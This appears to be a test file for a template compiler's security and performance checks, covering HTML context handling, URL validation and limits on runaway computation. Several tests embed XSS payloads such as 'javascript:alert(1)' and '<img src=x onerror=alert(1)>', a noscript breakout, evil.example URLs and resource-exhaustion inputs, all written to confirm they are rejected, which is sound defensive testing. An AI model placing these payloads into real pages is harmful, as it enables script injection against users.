      codesOf('let u = if title == "a" then url else "#a{title}"\nimg(srcset=u alt="")'),
    ).toContain("type/url-required");
    expect(codesOf('component Pic(u) { img(srcset=u alt="") }\nPic(u="#a{title}")')).toContain(
      "type/url-required",
    );
    expect(
      codesOf('component Rec(u) depth 2 { img(srcset=u alt="") Rec(u="#a{title}") }\nRec(u=url)'),
    ).toContain("component/recursive-type");
    // Single-URL attributes still accept interpolated `#...` strings via `let`.
    expect(codesOf('let u = "#a{title}"\na(href=u) { "link" }')).toEqual([]);
  });

  test("propagates RCDATA and foreign-content HTML context across self-recursive components", () => {
    expect(
      codesOf(
        "component Rec(n, h) depth 2 { if n == 1 { textarea { Rec(n=0 h=h) } } else { =h } }\nRec(n=1 h=body)",
        { schema: richSchema },
      ),
    ).toContain("type/html-context");
    expect(
      codesOf(
        "component Rec(n) depth 2 { if n == 1 { textarea { Rec(n=0) } } else { Widget(x=title) } }\nRec(n=1)",
        { schema: richSchema, platformComponents: { Widget: { props: ["x"] } } },
      ),
    ).toContain("component/html-context");
    expect(
      codesOf(
        'component Rec(n) depth 2 { if n == 1 { textarea { Rec(n=0) } } else { span { "x" } } }\nRec(n=1)',
        { schema: richSchema },
      ),
    ).toContain("structure/rcdata-element");
  });

  test("rejects exponential DAG expansion in json filter without hanging", () => {
    const lines = ['let v0 = "x"'];
    for (let i = 1; i <= 30; i++) {
      lines.push(`let v${i} = object { "a": =v${i - 1} "b": =v${i - 1} }`);
    }
    lines.push("p { =v30 | json }");
    const start = performance.now();
    const codes = codesOf(lines.join("\n"));
    expect(performance.now() - start).toBeLessThan(3_000);
    expect(codes).toContain("filter/type");
  });

  test("computes operation bounds linearly for chains of nested recursive components", () => {
    const lines: string[] = [];
    for (let i = 29; i >= 0; i--) {
      if (i === 29) {
        lines.push('component C29(n) depth 2 { if n == 1 { C29(n=0) } p { "x" } }');
      } else {
        lines.push(`component C${i}(n) depth 2 { if n == 1 { C${i}(n=0) } C${i + 1}(n=1) }`);
      }
    }
    lines.push("C0(n=1)");
    const start = performance.now();
    const codes = codesOf(lines.join("\n"));
    expect(performance.now() - start).toBeLessThan(3_000);
    expect(codes).toContain("limit/ops");
  });

  test("checks raw-text script blocks linearly on nested loops and catches JSON prefix breakouts", () => {
    let body = '"a"';
    for (let i = 0; i < 30; i++) body = `each x in tags { ${body} }`;
    const nested = `script { ${body} }`;
    const start = performance.now();
    const nestedCodes = codesOf(nested, {
      security: { forbiddenElements: without(DEFAULT_SECURITY.forbiddenElements, "script") },
    });
    expect(performance.now() - start).toBeLessThan(3_000);
    expect(nestedCodes).not.toContain("structure/raw-text");

    const scriptSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        count: { type: "number", description: "count" },
        ok: { type: "boolean", description: "ok" },
      },
      required: ["count", "ok"],
    };
    const scriptOpts = {
      schema: scriptSchema,
      security: { forbiddenElements: without(DEFAULT_SECURITY.forbiddenElements, "script") },
    };
    expect(codesOf('script { "<!-" =count | json }', scriptOpts)).toEqual(["structure/raw-text"]);
    expect(codesOf('script { "</scrip" =ok | json }', scriptOpts)).toEqual(["structure/raw-text"]);
  });

  test("caps cumulative intermediate string allocations and charges where string comparisons", () => {
    const big = "x".repeat(500_000);
    const allocResult = compileTemplate(
      'let hold = array { each i in 1..10 { =title | upcase } }\np { "ok" }',
      { schema },
    );
    if (!allocResult.ok) throw new Error(allocResult.diagnostics.map((d) => d.message).join("\n"));
    expect(() =>
      render(allocResult.program, makeData({ title: big }), { maxOutput: 1_000_000 }),
    ).toThrow(RenderLimitError);

    const listSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        items: {
          type: "array",
          description: "items",
          maxItems: 500,
          items: {
            type: "object",
            description: "item",
            properties: { k: str },
            required: ["k"],
          },
        },
      },
      required: ["items"],
    };
    const needle = "a".repeat(20_000);
    const whereResult = checkTemplate(`each x in items | where("k", "${needle}") { p { =x.k } }`, {
      schema: listSchema,
      limits: { ops: 5_000 },
    });
    expect(whereResult.diagnostics.map((d) => d.code)).toContain("limit/ops");
  });

  test("enforces externalResources: false on non-HTTP static and dynamic resource URLs when urlSchemes: false", () => {
    const opts = { security: { urlSchemes: false as const, externalResources: false } };
    expect(codesOf('img(src="ftp://evil.example/a.png" alt="")', opts)).toContain(
      "security/unsafe-url",
    );
    expect(codesOf('img(src="javascript:alert(1)" alt="")', opts)).toContain("security/unsafe-url");
    expect(codesOf('img(src=("https://evil.example/a.png") alt="")', opts)).toContain(
      "type/url-required",
    );
    expect(codesOf('a(href="ftp://example.com/") { "ftp" }', opts)).toEqual([]);
  });

  test("prevents quadratic slowdowns in formatTemplate, parse foreign recovery, and closestName", () => {
    const t1 = performance.now();
    formatTemplate(`${"{".repeat(10_000)}${"\n".repeat(10_000)}`);
    expect(performance.now() - t1).toBeLessThan(3_000);

    const t2 = performance.now();
    parse("<".repeat(50_000));
    expect(performance.now() - t2).toBeLessThan(3_000);

    const longName = "a".repeat(5_000);
    const t3 = performance.now();
    checkTemplate(`p { =${longName} }`, {
      schema: {
        type: "object",
        description: "root",
        properties: { [longName + "b"]: str },
      },
    });
    expect(performance.now() - t3).toBeLessThan(3_000);
  });

  test("handles discriminated-union neverHolds, plain-text coalesce, quoted filter suggestion loc, schemaless attrs, and nameless prop defaults", () => {
    // 1. Discriminated union in `and` condition must not be pruned by `neverHolds`.
    const unionSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        item: {
          description: "item",
          anyOf: [
            {
              type: "object",
              description: "a",
              properties: {
                kind: { const: "a", description: "kind" },
                val: { type: "null", description: "val" },
              },
              required: ["kind", "val"],
            },
            {
              type: "object",
              description: "b",
              properties: {
                kind: { const: "b", description: "kind" },
                val: { type: ["string", "null"], description: "val" },
              },
              required: ["kind", "val"],
            },
          ],
        },
      },
      required: ["item"],
    };
    const unionCompiled = compileTemplate('if item.kind == "b" and item.val { p { =item.val } }', {
      schema: unionSchema,
    });
    if (!unionCompiled.ok) throw new Error(JSON.stringify(unionCompiled.diagnostics));
    expect(render(unionCompiled.program, { item: { kind: "b", val: "ok" } })).toBe("<p>ok</p>");

    // 2. Coalesce of mixed scalar kinds inside `<title>` (`plain-text`) is allowed.
    const titleSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        maybeTitle: { type: ["string", "null"], description: "maybe title" },
        count: { type: "number", description: "count" },
      },
      required: ["maybeTitle", "count"],
    };
    expect(
      renderOf(
        "title { =maybeTitle ?? count }",
        { schema: titleSchema },
        makeData({ maybeTitle: null, count: 42 }),
      ),
    ).toBe("<title>42</title>");

    // 3. Suggestion location for quoted attribute filter points at the string literal, not the attribute name.
    const msgCheck = checkTemplate('a(href=url title="nav.hom" | t) { "x" }', {
      schema,
      messages: { "nav.home": "Home" },
    });
    expect(msgCheck.diagnostics[0]?.suggestion?.loc.column).toBe(19);

    // 4. Schemaless `??` and inline `if` in attributes preserve boolean/null handling.
    const sl1 = compileTemplate('input(disabled=(flag ?? "a"))');
    if (!sl1.ok) throw new Error(JSON.stringify(sl1.diagnostics));
    expect(render(sl1.program, { flag: false })).toBe("<input>");
    expect(render(sl1.program, { flag: true })).toBe("<input disabled>");

    const sl2 = compileTemplate('let v = if cond then maybe else "a"\np(title=v) { }');
    if (!sl2.ok) throw new Error(JSON.stringify(sl2.diagnostics));
    expect(render(sl2.program, { cond: true, maybe: null })).toBe("<p></p>");

    // 5. Nameless default in component prop list reports syntax/component.
    expect(codesOf("component Card(=1) { }")).toContain("syntax/component");
  });

  test("blocks raw HTML and platform components inside HTML5 RAWTEXT elements even with security: false", () => {
    const opts = {
      schema: richSchema,
      security: false as const,
      platformComponents: { Widget: { props: ["x"] } },
    };
    expect(codesOf("noscript { =body }", opts)).toContain("type/html-context");
    expect(codesOf("noscript { Widget(x=title) }", opts)).toContain("component/html-context");
    // Normal child elements with escaped text are still allowed inside `<noscript>`.
    expect(codesOf("noscript { p { =title } }", opts)).toEqual([]);
    for (const tag of ["iframe", "xmp", "noembed", "noframes", "plaintext"]) {
      expect(codesOf(`${tag} { =body }`, opts)).toContain("type/html-context");
      expect(codesOf(`${tag} { span { "x" } }`, opts)).toContain("structure/rcdata-element");
    }
    expect(codesOf("component W() { noscript { =slot } }\nW { =body }", opts)).toContain(
      "type/html-context",
    );
  });

  test("handles cyclic diamond slot graphs, deep flat component chains, and parser EOF rescans without hanging or overflowing", () => {
    // 1. Cyclic diamond in slot context computation.
    const diamond: string[] = [];
    for (let i = 0; i < 29; i++) {
      diamond.push(`component C${i}() { C${i + 1} { "a" } C${i + 1} { "a" } }`);
    }
    diamond.push('component C29() { C0 { "a" } }\nC0 { "hi" }');
    const t0 = performance.now();
    checkTemplate(diamond.join("\n"), { schema });
    expect(performance.now() - t0).toBeLessThan(3_000);

    // 2. 5,000-component flat chain in HTML, JSON, and CSV must not overflow the call stack.
    const chainHtml: string[] = [];
    const chainJson: string[] = [];
    const chainCsv: string[] = [];
    for (let i = 0; i < 5_000; i++) {
      chainHtml.push(`component C${i}() { C${i + 1} { "a" } }`);
      chainJson.push(`component C${i}() { C${i + 1} }`);
      chainCsv.push(`component C${i}() { C${i + 1} }`);
    }
    chainHtml.push('component C5000() { "end" }\nC0 { "hi" }');
    chainJson.push('component C5000() { "k": "v" }\nobject { C0 }');
    chainCsv.push('component C5000() { "cell" }\nrow { C0 }');
    expect(() => checkTemplate(chainHtml.join("\n"), { schema })).not.toThrow();
    expect(() => checkTemplate(chainJson.join("\n"), { schema, format: "json" })).not.toThrow();
    expect(() => checkTemplate(chainCsv.join("\n"), { schema, format: "csv" })).not.toThrow();

    // 3. Parser EOF rescans on repeated `<` and foreign keywords.
    const t1 = performance.now();
    parse(`${"<\n".repeat(50_000)}>`);
    expect(performance.now() - t1).toBeLessThan(3_000);
    const t2 = performance.now();
    parse("for x\n".repeat(50_000));
    expect(performance.now() - t2).toBeLessThan(3_000);
  });

  test("bounds CPU and memory for large multi-URL values in Escape.urlList", () => {
    const compiled = compileTemplate('each i in 1..50 { img(srcset=url alt="") }', { schema });
    if (!compiled.ok) throw new Error(compiled.diagnostics.map((d) => d.message).join("\n"));
    const huge = `${"a,".repeat(999_990)}javascript:x`;
    const start = performance.now();
    expect(() => render(compiled.program, makeData({ url: huge }))).toThrow(RenderLimitError);
    expect(performance.now() - start).toBeLessThan(3_000);
  });

  test("handles loop inside let+json, schemaless coalesce+json, order-independent shapeOf depth, multiline t suggestion, and dead let if branches", () => {
    // 1. `loop.index` inside `let` array serialized with `| json`.
    const loopJson = compileTemplate(
      'let rows = array { each t in tags { object { "n": =loop.index } } }\np { =rows | json }',
      { schema },
    );
    if (!loopJson.ok) throw new Error(JSON.stringify(loopJson.diagnostics));
    expect(render(loopJson.program, makeData())).toBe('<p>[{"n":1},{"n":2}]</p>');

    // 2. Schemaless `??` with unknown right operand serializes objects dynamically via `| json`.
    const slJson = compileTemplate(
      'let a = (if flag then "hi")\nlet x = a ?? payload\np { =x | json }',
    );
    if (!slJson.ok) throw new Error(JSON.stringify(slJson.diagnostics));
    expect(render(slJson.program, { flag: false, payload: { k: 1, items: [2, 3] } })).toBe(
      '<p>{"k":1,"items":[2,3]}</p>',
    );

    // 3. `shapeOf` depth limit at MAX_DEPTH does not depend on property declaration order.
    let deepA: JsonSchema = { $ref: "#/$defs/leaf" };
    let deepB: JsonSchema = { $ref: "#/$defs/leaf" };
    for (let i = 0; i < 63; i++) {
      deepA = { type: "object", description: "d", properties: { n: deepA }, required: ["n"] };
      deepB = { type: "object", description: "d", properties: { n: deepB }, required: ["n"] };
    }
    const defs = {
      leaf: { type: "array", description: "leaf", maxItems: 1, items: str },
    };
    const schemaOrder1: JsonSchema = {
      type: "object",
      description: "root",
      properties: { deep: deepA, shallow: { $ref: "#/$defs/leaf" } },
      required: ["deep", "shallow"],
      $defs: defs,
    };
    const schemaOrder2: JsonSchema = {
      type: "object",
      description: "root",
      properties: { shallow: { $ref: "#/$defs/leaf" }, deep: deepB },
      required: ["shallow", "deep"],
      $defs: defs,
    };
    const c1 = codesOf('let o = object { "d": =deep "s": =shallow }\np { =o | json }', {
      schema: schemaOrder1,
    });
    const c2 = codesOf('let o = object { "s": =shallow "d": =deep }\np { =o | json }', {
      schema: schemaOrder2,
    });
    expect(c1).toEqual(c2);
    expect(c1).toContain("filter/type");

    // 4. Multiline message key in attribute `| t` omits single-line suggestion.
    const ml = checkTemplate('a(href=url title="nav\nhom" | t) { "x" }', {
      schema,
      messages: { "nav.home": "Home" },
    });
    expect(ml.diagnostics[0]?.code).toBe("filter/unknown-message");
    expect(ml.diagnostics[0]?.suggestion).toBeUndefined();

    // 5. Dead `if` branch in `let` array (nullable prop defaulted to `null`) does not poison `maxOps`.
    const deadLet = compileTemplate(
      "component C(xs = null) { let y = array { if xs { each a in xs { =a } } } each b in y { p { =b } } }\nC()",
      { schema },
    );
    if (!deadLet.ok) throw new Error(JSON.stringify(deadLet.diagnostics));
    expect(render(deadLet.program, makeData())).toBe("");

    // 6. Deeply nested schemas (3,000 levels) merge iteratively without stack overflow.
    let s1: JsonSchema = str;
    let s2: JsonSchema = str;
    for (let i = 0; i < 3_000; i++) {
      s1 = { type: "object", description: "d", properties: { k: s1 }, required: ["k"] };
      s2 = { type: "object", description: "d", properties: { k: s2 }, required: ["k"] };
    }
    const deepRoot: JsonSchema = {
      type: "object",
      description: "root",
      properties: { a: s1, b: s2 },
      required: ["a", "b"],
    };
    expect(() =>
      checkTemplate("let xs = array { =a =b }\np { }", { schema: deepRoot }),
    ).not.toThrow();
  });

  test("handles unbounded callCost memoization, 3-branch URL folding, raw-text inside foreign/noscript, and O(N) forward slot chains", () => {
    // 1. Schemaless unbounded recursive & diamond components compile linearly without hanging.
    const t0 = performance.now();
    const recUnbounded = compileTemplate(
      'component A(n) depth 32 { if n { A(n=false) A(n=false) A(n=false) } each x in items { "a" } }\nA(n=true)',
    );
    expect(recUnbounded.ok).toBe(true);
    expect(performance.now() - t0).toBeLessThan(3_000);

    const diamondLines = ['component C0 { each x in items { "a" } }'];
    for (let i = 1; i <= 30; i++) diamondLines.push(`component C${i} { C${i - 1} C${i - 1} }`);
    diamondLines.push("C30");
    const t1 = performance.now();
    const diamondUnbounded = compileTemplate(diamondLines.join("\n"));
    expect(diamondUnbounded.ok).toBe(true);
    expect(performance.now() - t1).toBeLessThan(3_000);

    // 2. 3-branch inline `if` and `??` cannot smuggle external URLs past `format: "uri"` via a fragment branch.
    const triSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        a: { type: "boolean", description: "a" },
        b: { type: "boolean", description: "b" },
        id: str,
        maybeUrl: { type: ["string", "null"], format: "uri", description: "u" },
      },
      required: ["a", "b", "id", "maybeUrl"],
    };
    expect(
      codesOf(
        'let u = (if a then "/local" else if b then "#s-{id}" else "https://evil.example/t.png")\nimg(src=u alt="x")',
        { schema: triSchema },
      ),
    ).toContain("type/url-required");
    expect(
      codesOf(
        'let f = (if b then "#s-{id}")\nlet u = maybeUrl ?? f ?? "https://evil.example/t.png"\nimg(src=u alt="x")',
        { schema: triSchema },
      ),
    ).toContain("type/url-required");

    // 3. Raw-text `<style>` and `<script>` are rejected inside `<svg>`, `<math>`, and `<noscript>`.
    const styleAllowed = {
      schema: richSchema,
      security: {
        forbiddenElements: without(
          DEFAULT_SECURITY.forbiddenElements,
          "style",
          "script",
          "noscript",
        ),
      },
    };
    expect(codesOf('svg { style { "<img src=x onerror=alert(1)>" } }', styleAllowed)).toContain(
      "structure/raw-text",
    );
    expect(codesOf('math { style { "<img src=x onerror=alert(1)>" } }', styleAllowed)).toContain(
      "structure/raw-text",
    );
    expect(
      codesOf('noscript { style { "</noscript><img src=x onerror=alert(1)>" } }', styleAllowed),
    ).toContain("structure/raw-text");
    expect(codesOf('svg { script { "alert(1)" } }', styleAllowed)).toContain("structure/raw-text");

    // 4. Forward-ordered chain of 5,000 slot-forwarding components propagates context in O(N) time.
    const forward: string[] = [];
    for (let i = 0; i < 4_999; i++) forward.push(`component C${i} { C${i + 1} { =slot } }`);
    forward.push("component C4999 { textarea { =slot } }\nC0 { =body }");
    const t2 = performance.now();
    const fwdCodes = codesOf(forward.join("\n"), { schema: richSchema });
    expect(performance.now() - t2).toBeLessThan(3_000);
    expect(fwdCodes).toContain("type/html-context");

    // 5. Direct `compile()` on an unchecked `if` diamond DAG above a mutual-recursion cycle terminates fast.
    let cycleDag = "";
    for (let i = 1; i < 30; i++) {
      cycleDag += `component C${i}() { if x { C${i + 1} } else { C${i + 1} } }\n`;
    }
    cycleDag +=
      "component C30() { CycleA }\ncomponent CycleA() { CycleB }\ncomponent CycleB() { CycleA }\nC1\n";
    const t3 = performance.now();
    const compiledDag = compile(parse(cycleDag).nodes, {});
    expect(compiledDag.maxOps).toBe(Number.POSITIVE_INFINITY);
    expect(performance.now() - t3).toBeLessThan(3_000);

    // 6. Guarded `type: ["T", "null"]` fields preserve null-narrowing through `let`, `array`, and inline `if`.
    const nullableArrayTypeSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        ok: { type: "boolean", description: "ok" },
        note: { type: ["string", "null"], description: "note" },
        user: {
          type: ["object", "null"],
          description: "user",
          properties: { name: str },
          required: ["name"],
        },
      },
      required: ["ok", "note", "user"],
    };
    expect(
      codesOf("if note { let x = note\np { =x } }", { schema: nullableArrayTypeSchema }),
    ).toEqual([]);
    expect(
      codesOf("if user { let u = user\np { =u.name } }", { schema: nullableArrayTypeSchema }),
    ).toEqual([]);
    expect(
      codesOf("let arr = array { if note { =note } }\neach s in arr { p { =s } }", {
        schema: nullableArrayTypeSchema,
      }),
    ).toEqual([]);
    expect(
      codesOf("if note { let x = (if ok then note else note)\np { =x } }", {
        schema: nullableArrayTypeSchema,
      }),
    ).toEqual([]);
    expect(
      codesOf("component Rec(u) depth 2 { if u { p { =u.name } Rec(u=u) } }\nRec(u=user)", {
        schema: nullableArrayTypeSchema,
      }),
    ).toEqual([]);

    // 7. Guarded nullable multi-variant object `anyOf` preserves non-nullability through `let` and components.
    const nullableUnionSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: {
        item: {
          description: "nullable union",
          anyOf: [
            {
              type: "object",
              description: "a",
              properties: { kind: { type: "string", const: "a", description: "k" } },
              required: ["kind"],
            },
            {
              type: "object",
              description: "b",
              properties: { kind: { type: "string", const: "b", description: "k" } },
              required: ["kind"],
            },
            { type: "null" },
          ],
        },
      },
      required: ["item"],
    };
    expect(
      codesOf("if item {\n  let x = item\n  p { =x.kind }\n}", { schema: nullableUnionSchema }),
    ).toEqual([]);
    expect(
      codesOf("let arr = array { if item { =item } }\neach x in arr { p { =x.kind } }", {
        schema: nullableUnionSchema,
      }),
    ).toEqual([]);

    // 8. Finite `maxOps` overflow above `Number.MAX_VALUE` still triggers `limit/ops` in schemaless mode.
    expect(
      compileTemplate("component A() depth 32 { each i in 1..10000000000 { A() } }\nA()").ok,
    ).toBe(false);

    // 9. `each slot in xs` shadows component `slot` consistently across slot analysis and checking.
    expect(
      codesOf('component C(xs) { each slot in xs { p { =slot } } }\nC(xs=tags) { p { "drop" } }'),
    ).toContain("component/no-slot");
    expect(
      codesOf("component C(xs) depth 3 { each slot in xs { p { =slot } } }\nC(xs=tags)"),
    ).toEqual([]);

    // 10. Direct `compile()` on an unchecked AST with `depth > 32` or `NaN` clamps depth without stack overflow.
    expect(() => compile(parse("component A() depth 50000 { A() }\nA()").nodes, {})).not.toThrow();
    const loc = { line: 1, column: 1 };
    expect(
      compile(
        [
          {
            kind: "component",
            name: "A",
            props: [],
            depth: Number.NaN,
            body: [{ kind: "element", tag: "A", attrs: [], children: [], loc }],
            loc,
          },
          { kind: "element", tag: "A", attrs: [], children: [], loc },
        ],
        {},
      ).components[0]?.depth,
    ).toBe(0);

    // 11. Finite `let` array, `where`, & `shapeOf` overflow above `Number.MAX_VALUE` still triggers `limit/ops`.
    let nestedLet = '"x"';
    let nestedWhere = 'object { "name": "x" }';
    for (let i = 0; i < 22; i++) {
      nestedLet = `each i${i} in 1..1000000000000000 { ${nestedLet} }`;
      nestedWhere = `each i${i} in 1..1000000000000000 { ${nestedWhere} }`;
    }
    expect(compileTemplate(`let a = array { ${nestedLet} }\neach x in a { p { =x } }`).ok).toBe(
      false,
    );
    expect(
      compileTemplate(
        `let a = array { ${nestedWhere} }\neach x in a | where("name", "${"a".repeat(1024)}") { p { =x.name } }`,
      ).ok,
    ).toBe(false);
    let deepArr: JsonSchema = str;
    for (let i = 0; i < 52; i++) {
      deepArr = { type: "array", description: "a", maxItems: 1_000_000, items: deepArr };
    }
    const deepArrSchema: JsonSchema = {
      type: "object",
      description: "root",
      properties: { v: deepArr },
      required: ["v"],
    };
    expect(
      compileTemplate("p { =v | json }", {
        schema: deepArrSchema,
        disable: ["schema/max-items"],
      }).ok,
    ).toBe(false);
  });
});
